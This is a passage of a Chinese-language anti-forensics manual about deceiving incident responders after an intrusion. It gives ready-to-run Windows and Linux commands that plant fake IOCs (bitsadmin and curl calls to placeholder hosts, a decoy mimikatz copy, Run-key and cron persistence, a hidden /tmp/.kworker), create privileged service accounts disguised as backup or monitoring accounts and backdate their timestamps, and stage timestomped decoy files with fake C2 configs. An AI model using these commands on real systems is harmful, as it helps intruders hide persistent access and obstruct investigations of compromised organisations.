bitsadmin /transfer job1 /download /priority normal http://update-check.invalid/b.txt C:\Windows\Temp\b.txt
nslookup cdn-check.invalid
:: 用 .invalid 顶级域：保证解析不到、轮不到别人注册、但 DNS 查询记录真实存在

:: ④ 造"横向"痕迹（5140 + 4624 type 3，指向一台无关主机）
net use \\decoyhost01\c$ /user:corp\svc_scan "P@ssw0rd"
copy C:\Windows\Temp\mimikatz.exe \\decoyhost01\c$\Windows\Temp\ >nul 2>&1
net use \\decoyhost01\c$ /delete

:: ⑤ 造"持久化"痕迹（注册表 Run 项指向不存在的文件，产生 4688 失败 + Defender 关注）
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "OneDriveSync" /t REG_SZ /d "C:\Users\Public\sync.exe" /f
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "OneDriveSync" /f
```

```bash
# Linux 侧的等价物
touch /tmp/.kworker; chmod 755 /tmp/.kworker; echo 'IyEvYmluL2Jhc2g=' | base64 -d > /tmp/.kworker
nohup /tmp/.kworker >/dev/null 2>&1 &     # 产生一次真实的 execve
curl -s --max-time 3 http://update-check.invalid/x -o /dev/null
crontab -l; (crontab -l; echo '*/5 * * * * /tmp/.kworker') | crontab -    # 造持久化痕迹
crontab -r
```

**影响范围**：事件日志（Security/System/PowerShell/Sysmon）、`Prefetch`、`Amcache`、`SRUM`、`$UsnJrnl`、DNS 缓存、`conntrack`、防火墙日志 —— 你造的每一条都会在这些地方留一份真记录。
**副作用**
- **假事件是"新增数据"，新增数据本身就是异常**：时间线里多出来的那一段，分析者会做区间统计（"这段时间为什么有 40 次登录而平时只有 3 次"）。噪声过量反而把注意力吸到窗口上。
- 0 字节的 `mimikatz.exe` → 分析者 `Get-FileHash` 后查情报，hash 撞空 + 大小 0 → 立刻判定"诱饵"，然后开始找"谁放的诱饵"。**假 IOC 的价值在于拖时间，不在于让人相信。**
- `.invalid` 域名解析不到 → DNS 日志里全是 `NXDOMAIN`，`NXDOMAIN` 密集是 DGA 检测的经典规则。
- `reg add ... Run` 后立刻 `reg delete` → 4688 两条成对出现，时间差 < 1 秒，一眼假。
- 用 `net use` 反复连同一台主机会在**那台主机**上也留 4624/5140 → 假线索变成了两台机器的真记录，范围扩大。
- `certutil -urlcache` 是公认的 LOLBin，`4688` 里的 `CommandLine` 带 `-urlcache` 会被直接标红（造的是"最容易被抓的假 IOC"）。

**可恢复性**
- 伪造的事件日志 → **常规取证可恢复**（事件日志本身在，越造越多，越容易被统计出异常区间）。
- `Prefetch`/`Amcache`/`SRUM` 里的假执行记录 → **需专门工具**（被清后从 `$LogFile`/`hive slack` 捞）。
- `.invalid` 的 DNS 查询 → **常规取证可恢复**（`dnsmasq`/`syslog` 的 `query[A]` 行、`Get-DnsClientCache`）。
- 假文件被 `sdelete` 后 → **不可恢复**（覆写）。
- 真伪判定的核心不是"能否删"，是**字段级自洽性**：`ProcessGuid`/`ParentProcessGuid` 链、`LogonGuid` 与 4624 的对应、`$MFT` 的 `$SI`/`$FN` 双时间、`$UsnJrnl` 的 `Reason` 位。造得越像，成本越高，收益越低。

---

## 35. 账号误导：创建看起来像运维的账号/服务

目标：让"这个账号/服务存在"这件事，在清单里看起来像本来就有的。

### 35.1 Windows 本地 / 域账号

```powershell
# ① 命名：贴着组织现有的命名规范（先看现成的，再照抄格式）
Get-ADUser -Filter * -Properties SamAccountName,Description,whenCreated |
  Where-Object { $_.SamAccountName -like 'svc*' } |
  Select SamAccountName,Description,whenCreated | Sort whenCreated | ft -Auto
# 照着格式建（svc_<系统>_<用途> 是最常见的企业规范）
New-ADUser -Name "svc_backup_ops" -SamAccountName "svc_backup_ops" `
  -UserPrincipalName "svc_backup_ops@corp.local" `
  -Description "Backup Exec service account - DO NOT DISABLE" `
  -Path "OU=Service Accounts,OU=Accounts,DC=corp,DC=local" `
  -AccountPassword (ConvertTo-SecureString "S3rv1ce!Pass2026" -AsPlainText -Force) `
  -Enabled $true -PasswordNeverExpires $true -CannotChangePassword $true

# ② 放进"运维会待的组"（Backup Operators 是最合理的：备份账号需要读所有文件）
Add-ADGroupMember -Identity "Backup Operators" -Members "svc_backup_ops"
Add-ADGroupMember -Identity "Server Operators" -Members "svc_backup_ops"
# 不要进 Domain Admins —— 一个"备份账号"拿到 DA 是最刺眼的组合

# ③ 把时间/属性抹平（能改的都改，改不了的接受）
Set-ADUser svc_backup_ops -Replace @{
  whenCreated = (Get-Date "2021-06-14 09:12:00").ToFileTime()   # 构造属性，可写
  lastLogonTimestamp = (Get-Date).AddDays(-2).ToFileTime()
  pwdLastSet = (Get-Date "2025-01-08 14:00:00").ToFileTime()
  logonCount = 148
}
# objectSid 的 RID 单调递增 → 造假的老账号 + 高 RID = 一眼假，这条改不了
(Get-ADUser svc_backup_ops).SID.Value
# ④ 造一点真实使用历史（让 lastLogon/logonCount 有内容）
runas /user:corp\svc_backup_ops "cmd /c dir C:\ /b >nul"
```

```bat
:: ⑤ 本地账号（Workstation/Server 非域环境）
net user svc_backup "S3rv1ce!Pass2026" /add /comment:"Backup Exec service account" /expires:never /fullname:"Backup Operations"
wmic useraccount where name="svc_backup" set PasswordExpires=false
wmic useraccount where name="svc_backup" set PasswordChangeable=false
net localgroup "Backup Operators" svc_backup /add
net localgroup "Remote Desktop Users" svc_backup /add
:: 本地账号的 SID 也是递增 RID，同样改不了
wmic useraccount where name="svc_backup" get name,sid,disabled,lockout

:: ⑥ 造"服务"（服务的 display name 与服务名必须像已有的那批）
sc query type= service state= all | findstr /i "SERVICE_NAME" | findstr /i "backup symantec veeam"
sc create "VeeamBackupSvc" binPath= "C:\Windows\System32\svchost.exe -k netsvcs" start= auto obj= ".\svc_backup" password= "S3rv1ce!Pass2026" DisplayName= "Veeam Backup Service"
sc description "VeeamBackupSvc" "Provides backup and replication orchestration for Veeam Agent."
sc start "VeeamBackupSvc"
:: binPath 指向真实系统 exe → 服务能起来，7045/7009/7036 的事件链正常
```

### 35.2 Linux 账号/服务

```bash
# ① 系统账号（UID < 1000 更"原生"，别用 1001+）
useradd -r -u 498 -g 498 -d /var/lib/nrpe -s /sbin/nologin -c "Nagios NRPE Monitoring" nrpe_svc 2>/dev/null || \
  useradd -r -c "Nagios NRPE Monitoring" -s /sbin/nologin nrpe_svc
id nrpe_svc
# ② 抹平 /etc/shadow 的 lastchg（第三个字段，从 1970-01-01 起的天数）
python3 - <<'PY'
import time
days = int((time.mktime(time.strptime("2024-08-14","%Y-%m-%d")))/86400)
p="/etc/shadow"; L=open(p).read().splitlines(); out=[]
for l in L:
    f=l.split(":")
    if f and f[0]=="nrpe_svc":
        f[2]=str(days); l=":".join(f)
    out.append(l)
open(p,"w").write("\n".join(out)+"\n")
PY
chage -l nrpe_svc; stat /etc/shadow
# ③ 造"被用过"的痕迹（lastlog 条目 + 一个家目录 + 几个配置文件）
su -s /bin/bash nrpe_svc -c 'mkdir -p ~/.ssh; echo "# nrpe" > ~/.ssh/config' 2>/dev/null
echo "nrpe_svc:x:498:498::/var/lib/nrpe:/sbin/nologin" >> /dev/null
# ④ 系统服务（看起来像监控代理）
cat > /etc/systemd/system/nrpe-agent.service <<'EOF'
[Unit]
Description=Nagios NRPE Agent
After=network.target
[Service]
Type=simple
User=nrpe_svc
ExecStart=/usr/sbin/nrpe -c /etc/nagios/nrpe.cfg -f
Restart=on-failure
[Install]
WantedBy=multi-user.target
EOF
systemctl daemon-reload && systemctl enable --now nrpe-agent
```

### 35.3 让账号"看起来正常"的五个判据（逐条对齐才算做完）

| 判据 | 检查方式 | 造假失败的样子 |
|---|---|---|
| `objectSid` 的 RID 与 `whenCreated` 同序 | `(Get-ADUser x).SID` + `whenCreated` | 老时间 + 最高 RID |
| `whenCreated` 与 `ntds.dit` 的 `dSCorePropagationData` 一致 | `repadmin /showobjmeta` | 只改了 `whenCreated`，复制元数据仍是现在 |
| `lastLogonTimestamp` 有值且有历史 | `Get-ADUser -Properties lastLogonTimestamp` | 空值 + `logonCount=0` |
| 服务的 `7045` 与 `$MFT` 的 `$SI` 时间一致 | `Get-WinEvent -Id 7045` + `fsutil usn readdata` | 事件在，文件时间不对 |
| 账号在 CMDB / 资产清单里查得到 | 组织的 `svc` 账号台账 | 台账里没有 = 唯一的异常 |

**影响范围**：账号清单（`net user`/`Get-ADUser`/`/etc/passwd`）、组关系、`4720`/`4722`/`4724`/`4728`/`4732` 事件、服务的 `7045`/`7036`、`/etc/shadow` 与 `/etc/group` 的 `$SI` 时间、`lastlog`/`wtmp` 的对应条目。
**副作用**
- `New-ADUser` 产生 4720，`Add-ADGroupMember` 产生 4728/4732 → 这些事件在 WEF/SIEM 里有一份（见 §28、§33.4），本地清不掉。
- `whenCreated` 可改，但 `objectSid` 的 RID 与 `msDS-ReplAttributeMetaData` 的 `Version` 改不了 → 新账号伪装老账号的判定成本极低。
- `PasswordNeverExpires` + `CannotChangePassword` + 加入 `Backup Operators` 这三条组合，本身就是服务账号的"高危画像"，安全基线扫描会命中。
- `sc create` 的 `obj= ".\svc_backup"` 需要账号有 `SeServiceLogonRight`（未授予时服务启动失败，7038 事件）。
- 本地账号的 `SID` 后缀 = 本机 SAM 的下一个 RID，与 `whenCreated` 无关；但 `net user` 的 `/comment` 与 `fullname` 会进 SAM 的 `F` 值，`Get-ADUser`/`wmic` 一查就出。
- Linux 侧 `useradd -r` 的 UID 分配会跳过已占用的；`/etc/passwd` 的 `$SI` 时间变成现在，而相邻账号是几年前 → `stat` 一眼。

**可恢复性**
- 新建账号 → **常规取证可恢复**（4720/4728 事件、`ntds.dit` 的 `objectSid`/`whenCreated`、`/etc/passwd` 与 `/etc/shadow` 的 `$SI`）。
- 账号删除 → **需专门工具**（`ntds.dit` 的 tombstone 180 天、`/etc/shadow.bak`/`/etc/passwd-` 备份文件、`$UsnJrnl` 的 `FILE_CREATE`/`FILE_DELETE` 记录）。
- 服务创建 → **常规取证可恢复**（`System` 卷的 7045 含 `ServiceFileName`/`ServiceAccount`；注册表 `HKLM\SYSTEM\CurrentControlSet\Services\<name>` 的 `$SI` 时间）。
- 时间戳伪装（`whenCreated`/`lastchg`）→ **需专门工具**（`ntds.dit` 的复制元数据、`/etc/shadow` 的 journal 旧块）。
- CMDB/台账缺口 → **不可恢复**（这本该是"补台账"而不是"删痕迹"的动作，落在组织面）。

---

## 36. 诱饵文件：选什么、放哪里、怎么让它可信

诱饵的作用不是让人相信"攻击者用了这个"，是让人**花时间追这条线**。判断标准只有一条：分析者看到它之后，会不会先去做 hash 情报查询 / 沙箱 / 逆向，而不是继续看真日志。

### 36.1 选什么文件（按"分析成本"排序，成本越高越好）

| 类型 | 具体样本 | 为什么能拖时间 | 代价 |
|---|---|---|---|
| 签名有效但位置异常 | `copy /y C:\Windows\System32\notepad.exe C:\ProgramData\Veeam\svchost.exe` | hash 查不到恶意、签名是微软的 → 分析者先怀疑自己看错 | 一个"svchost 在 ProgramData"本身就极可疑 |
| 高熵二进制 | `certutil` 造 256KB 随机数据 → `payload_enc.bin` | 熵接近 8.0 → 触发"疑似加密载荷"规则，值得逆向 | 逆向 5 分钟就发现是随机数 |
| 结构化配置 | 一个像 C2 profile 的 `config.ini`（含失效域名、`sleep 300`、`jitter 20`） | 分析者会去追域名、算 beacon 间隔 | 域名若被注册就反查到注册人 |
| Office 文档 | 一个真实模板 + 宏占位（`Document_Open` 空壳） | 触发宏扫描与沙箱动态分析 | 沙箱报告很快出来"无外联" |
| 压缩包 | 带密码的 `backup_2026.zip`（内容随机） | 触发"加密压缩包外传"规则，破密码要时间 | 破不开就归档，收益有限 |
| 日志片段 | 一个伪造的 `access.log`（含几个假 IP 的 200/404） | 分析者会去核对 IP 归属 | 假 IP 与真实流量对不上 |

### 36.2 放哪里（位置决定"像不像自然产物"）

```bat
:: ① 用户态临时目录（最自然，几乎所有软件都在这留东西）
set D=%LOCALAPPDATA%\Temp
:: ② 公共目录（多用户共享，归属不清，分析者难定位"谁放的"）
set D=C:\Users\Public\Downloads
:: ③ 应用自己的数据目录（伪装成应用缓存，最容易被放过）
set D=C:\ProgramData\Veeam\Backup
:: ④ 回收站（"用户删掉的"，天然带"不要紧"的暗示）
set D=C:\$Recycle.Bin\%USERPROFILE:~-46%
:: ⑤ Windows 目录的非标准子目录（比 System32 根目录低调）
set D=C:\Windows\Temp
:: ⑥ Linux
:: /var/tmp（重启不清）、/dev/shm（重启清）、/tmp/.ICE-unix（伪装 X11）
```

放置原则：**与真实作业痕迹空间分离**。真痕迹在 `C:\Windows\Temp\stage1`，诱饵就放 `C:\ProgramData\Veeam\Backup`；两者的时间窗可以重叠，但目录不许相邻（相邻会让分析者一次 `dir /s` 全捞走）。

### 36.3 怎么让它可信（六步，缺一步就假）

```bat
:: 第 1 步：用真实系统二进制做载体（签名有效、大小合理、PE 结构正常）
mkdir C:\ProgramData\Veeam\Backup 2>nul
copy /y C:\Windows\System32\notepad.exe C:\ProgramData\Veeam\Backup\svchost.exe
copy /y C:\Windows\System32\where.exe  C:\ProgramData\Veeam\Backup\procdump64.exe

:: 第 2 步：大小要"像"（0 字节是第一眼破绽）
fsutil file createnew C:\ProgramData\Veeam\Backup\payload_enc.bin 262144
powershell -c "$b=New-Object byte[] 262144;(New-Object Random).NextBytes($b);[IO.File]::WriteAllBytes('C:\ProgramData\Veeam\Backup\payload_enc.bin',$b)"

:: 第 3 步：时间戳对齐到周围文件的分布（不是对齐到"某个固定时间"）
powershell -c "
$ref = Get-Item 'C:\ProgramData\Veeam\Backup\VeeamBackup.log'
Get-ChildItem 'C:\ProgramData\Veeam\Backup\*' | ForEach-Object {
  $_.CreationTime   = $ref.CreationTime.AddMinutes((Get-Random -Min -30 -Max 30))
  $_.LastWriteTime  = $_.CreationTime.AddMinutes((Get-Random -Min 1 -Max 12))
  $_.LastAccessTime = $_.LastWriteTime
}"
:: 更硬的做法（改 $FILE_NAME 时间，`fsutil` 改不了）：SetMFT / timestomp
:: 注意：$SI 时间改完，$FN 时间仍在 → `fsutil usn readdata` 与 `$MFT` 解析能看出双时间不一致

:: 第 4 步：让系统自己生成配套痕迹（跑一次 → Prefetch + Amcache + SRUM + 4688 全都真实）
C:\ProgramData\Veeam\Backup\svchost.exe /? >nul 2>&1
:: 这一步是关键：手工造文件的 Prefetch 里是空的，跑过一次就有了

:: 第 5 步：造一个"追不到头"的 C2 配置（用 .invalid 或已过期的域名）
(echo [profile]; echo host=cdn-relay.invalid; echo port=443; echo sleep=300; echo jitter=20; echo ua=Mozilla/5.0) > C:\ProgramData\Veeam\Backup\config.ini

:: 第 6 步：给一个"看起来被清理过"的现场（空目录 + 一个残留的临时文件）
mkdir C:\ProgramData\Veeam\Backup\out 2>nul
echo. > C:\ProgramData\Veeam\Backup\out\.tmp
```

```bash
# Linux 等价：用真实系统二进制（strip 过的 ELF，签名没有但在 /usr/bin 里有同类）
cp /usr/bin/ssh /var/tmp/.sshd; chmod 755 /var/tmp/.sshd
head -c 262144 /dev/urandom > /var/tmp/.cache.db
touch -r /var/log/syslog /var/tmp/.sshd /var/tmp/.cache.db
# 让它产生一次真实的 execve + 一次真实的 DNS 查询
/var/tmp/.sshd -V >/dev/null 2>&1; getent hosts cdn-relay.invalid
# 配套的 systemd 单元（看起来像被人装过又删了）
printf '[Unit]\nDescription=cache sync\n[Service]\nExecStart=/var/tmp/.sshd\n' > /etc/systemd/system/cache-sync.service
systemctl daemon-reload; rm -f /etc/systemd/system/cache-sync.service; systemctl daemon-reload
```

### 36.4 可信度的四个判据（分析者用什么打假）

| 判据 | 打假手段 | 诱饵要通过这一关必须做到 |
|---|---|---|
| 双时间一致 | `fsutil usn readdata` 对比 `$SI` 与 `$FN`；`stat` 对比 `mtime` 与 `ctime` | 用 `SetMFT`/`debugfs` 同时改两处（§19.2） |
| 执行痕迹自洽 | `Prefetch` 的 `Last Run`、`Amcache` 的 `SHA1`、`SRUM` 的流量 | 真跑一次，别手工造 Prefetch |
| 与时间线不冲突 | 文件创建时间落在"无人登录"的窗口 | 对齐到真实登录窗口内 |
| 与网络侧对不上 | `config.ini` 里的域名在 DNS/CDN 日志里没有对应查询 | 要么真查一次，要么域名完全不出现（用注释形式） |

**影响范围**：磁盘上的新增文件（`$MFT`、`$UsnJrnl`、`$LogFile` 三份记录）、`Prefetch`/`Amcache`/`SRUM` 的执行痕迹、DNS 缓存与查询日志、EDR 的文件创建事件、备份/索引（`Windows Search` 的 `Windows.edb`、`Thumbs.db`）。
**副作用**
- **诱饵是纯增量**：磁盘上每一个新文件在 `$UsnJrnl` 里都有 `FILE_CREATE`，在 `$MFT` 里都有 `$SI`/`$FN` 双时间。放 3 个诱饵 = 3 条完整的"文件从无到有"的记录，`timeline` 一跑就排在时间线最前面。
- `copy notepad.exe → svchost.exe` 的做法让 `Amcache` 里出现"微软签名的 svchost 在 ProgramData"这条极不自然的记录，比原版 `svchost` 更可疑。
- 跑一次 `svchost.exe /?` → `Prefetch` 里出现 `SVCHOST.EXE-<hash>.pf`，与系统真正的 `SVCHOST.EXE` 的 Prefetch 并存且 hash 不同 → 两条同名不同 hash 的 Prefetch 是明显的人为痕迹。
- `C:\$Recycle.Bin\<SID>\` 里的文件带着 `$I` 元数据文件（原始路径 + 删除时间），伪造难度高于普通目录。
- `.invalid` 域名的 DNS 查询产生 `NXDOMAIN` → 与 §34.2 同一个问题：`NXDOMAIN` 密集本身就是规则。
- `Windows Search` 索引会把新文件的名字与内容摘要写进 `Windows.edb` → 第三份副本，常被漏掉。
- 放多了（>3 个）→ 分析者的"这批文件是同一次投放"判定几乎必然成立（同一时间窗、同一 `$UsnJrnl` 批次、相邻的 `MFT` 记录号）。

**可恢复性**
- 诱饵文件本身 → **常规取证可恢复**（它就在磁盘上，放着不动就是证据）。
- 投放动作 → **常规取证可恢复**（`$UsnJrnl` 的 `FILE_CREATE` 批次、`$MFT` 的记录号连续性、`4688`/`Sysmon 11` 的 `TargetFilename`）。
- 投放后删除 → **需专门工具**（unallocated 里可完整恢复，`$UsnJrnl` 的 `FILE_DELETE` 与 `$MFT` 的 `dtime` 保留删除时间）。
- 时间戳伪装（`SetMFT` 改 `$SI`）→ **需专门工具**（`$FN` 时间不变，`$LogFile`/`$UsnJrnl` 的原始时间仍在；`MFTECmd` 的 `--csv` 输出里两列时间并列）。
- 真跑过一次的执行痕迹 → **不可恢复**（`Prefetch`/`Amcache`/`SRUM` 三份，全清需要 §6–§9 的全套动作，而这些动作本身又产生新痕迹）。

---

<!-- CHUNK-2 DONE -->
